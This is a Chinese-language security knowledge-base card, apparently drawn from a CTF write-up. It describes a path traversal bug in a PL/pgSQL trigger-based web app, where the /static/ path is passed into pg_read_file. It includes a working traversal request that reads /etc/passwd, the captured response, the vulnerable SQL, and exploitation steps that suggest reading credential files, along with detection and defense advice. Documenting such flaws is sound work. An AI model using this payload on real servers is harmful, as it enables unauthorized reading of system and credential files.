---
id: web-generic-file-inclusion-plpgsql-pg-read-file-static-path-traversal
title: PL/pgSQL 触发器 Web 应用的 /static/ 处理把后缀 path 直拼 pg_read_file('<app>/static/' || path)：../ 目录遍历任意文件读
type: scenario
domain: web
path: web/generic/file-inclusion
technique: plpgsql-static-path-traversal-pg-read-file
tags:
- web
- postgresql
- plpgsql
- path-traversal
- arbitrary-file-read
- pg-read-file
- static
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1334
  verified_at: '2026-12-16T21:51:17+08:00'
  notes: 已对照原文全文与图片（09 截图 raw_request=GET /static/../../../../etc/passwd、raw_response 为 /etc/passwd 内容）核对：route_static 触发器、substring(NEW.path,9)、regexp_split_to_array、pg_read_file 拼接均与原文 SQL 一致；已把无据的“（chroot/本地数据库）”字样改为“本地验证成功（未说明本地环境细节）”，远端 500 边界照录原文；confidence=medium 合理；原文无受影响版本与 CVE。
url: /docs/web/generic/file-inclusion/web-generic-file-inclusion-plpgsql-pg-read-file-static-path-traversal/
draft: false
kb_aliases:
- pg_read_file 路径遍历
- plpgsql 任意文件读取
- /static/ 目录遍历
- 纯 SQL Web 应用文件读取
- pg_read_file 任意文件读取
- 数据库触发器 Web 路由路径穿越
---

## 一句话结论

某用 PL/pgSQL 触发器实现 HTTP 路由的应用里，`/static/` 路径由 `serve_static(uid, substring(path, 9))` 处理：去掉 `/static/` 前缀后的 `path` 不做规范化、也不拒绝 `..`，直接拼进 `pg_read_file('<app>/static/' || path)` 并写回 `web.response.body`；请求 `GET /static/../../../../etc/passwd` 即可把服务器任意文件读进响应体（原文本地复现环境实测成功；同一 payload 在远端题目环境返回 500，原因作者未查明）。

## 原理

- **纯 SQL 的 Web 应用**：HTTP 请求被写入 `web.request` 表，一串 BEFORE INSERT 触发器按路径依次调用 PL/pgSQL 函数完成解析与业务，再往 `web.response` 写响应。
- **静态路由触发器**：
  - `CREATE TRIGGER route_static BEFORE INSERT ON web.request ... WHEN (substring(NEW.path, 1, 8) = '/static/') EXECUTE PROCEDURE web.handle_static();`
  - `web.handle_static()` 调用 `PERFORM web.serve_static(NEW.uid, substring(NEW.path, 9));`（去掉 `/static/` 前缀）。
- **漏洞函数**：
  - `web.serve_static(uid uuid, path text)`：`regexp_split_to_array(path, '\.') INTO dot_parts`，取最后一段作扩展名查 `web.mime_type` 写 `Content-Type`；然后
    `INSERT INTO web.response (request_uid, status, status_text, body) VALUES (uid, 200, 'Ok', pg_read_file('<app>/static/' || path))`。
  - `path` 是请求 URI 剩下的原始文本，没做 `..` 归一化或前缀校验，`../` 可跳出静态目录；`pg_read_file` 用数据库进程权限读文件（需 PostgreSQL superuser 或 `pg_read_server_files` 角色，本题环境具备）。
- **原文证据**：`web.request` 一行 raw_request 为 `GET /static/../../../../etc/passwd HTTP/1.1 ...`，对应 raw_response 为 `HTTP/1.1 200 Ok` + `/etc/passwd` 内容（`root:x:0:0:root:/root:/bin/bash` 等）。
- **边界**：原文称本地验证成功（未说明本地环境细节），远端题目服同 payload 一直 500、原因不明；故本卡 confidence=medium，仅把“源码级 + 本地复现”的任意文件读视为已验证，不宣称远端已打通。

## 触发条件

- 目标以 PL/pgSQL 触发器/函数实现 HTTP 路由（`web.request`/`web.response` 模式）或等价的“SQL 层处理静态文件”写法；
- `/static/` 处理把未规范化的路径后缀拼进 `pg_read_file`；
- 执行该函数的数据库角色有读服务器文件权限（superuser 或 `pg_read_server_files`）；
- 攻击者能发 HTTP 请求到该应用（未认证）。

## 利用步骤

1. 试探 `/static/` 路由（如请求存在的静态资源）确认命中 `route_static`。
2. 计算穿越层数：静态路径是 `<app>/static/`（相对 PostgreSQL 数据目录），用若干 `../` 回到根后再写目标路径。
3. 发 `GET /static/../../../../etc/passwd HTTP/1.1`；`serve_static` 拼出 `<app>/static/../../../../etc/passwd` 交给 `pg_read_file`，结果写入 `web.response.body` 返回 200 Ok。
4. 读取其它敏感文件（配置、凭据等；原文仅演示 `/etc/passwd`）。
5. 注意：原文远端题目服对该 payload 返回 500（可能受 `pg_read_file` 权限/路径差异影响），本地复现环境成功。

## PoC

```http
GET /static/../../../../etc/passwd HTTP/1.1
Host: <target>
Accept: */*
Connection: keep-alive
```

```
HTTP/1.1 200 Ok

root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
```

```sql
CREATE FUNCTION web.serve_static(uid uuid, path text) RETURNS void AS $$
...
  INSERT INTO web.response (request_uid, status, status_text, body)
  VALUES (
    uid, 200, 'Ok',
    pg_read_file('<app>/static/' || path)      -- path 未规范化，../ 可穿越
  );
END;
$$ LANGUAGE plpgsql;
```

## 变体与关联

- 同应用竞态卡：[[web-generic-race-condition-two-step-login-session-user-uid-swap]]（同一套 PL/pgSQL Web 应用的另一条洞，原文最终用它拿 flag）。
- 关联（其他 `pg_read_file` 读写场景，均为 SQL 注入语境，非同链）：[[web-generic-sqli-postgres-copy-to-program-rce]]、[[web-generic-sqli-postgresql-lo-import-file-read-write]]、[[web-generic-sqli-weknora-database-query-comment-bypass-file-read]]。
- 变体：若 `pg_read_file` 不可用（权限不足），换用其他读文件/列目录函数或经 SQL 错误回显；`..` 的编码/重复取决于前置是否还有 Web 服务器规范化。

## 检测与防御

- 检测：请求 URI 含 `/static/../`、`%2e%2e`；SQL 函数中 `pg_read_file` 参数含 `..`；响应体出现 passwd 类内容；数据库日志中 `pg_read_file` 越界路径。
- 防御：对拼接路径做规范化并校验必须位于静态根内（拒绝 `..` 段，或 realpath 后做前缀比较）；应用数据库角色降权、不给 superuser / `pg_read_server_files`；不用 `pg_read_file` 读用户可控路径。
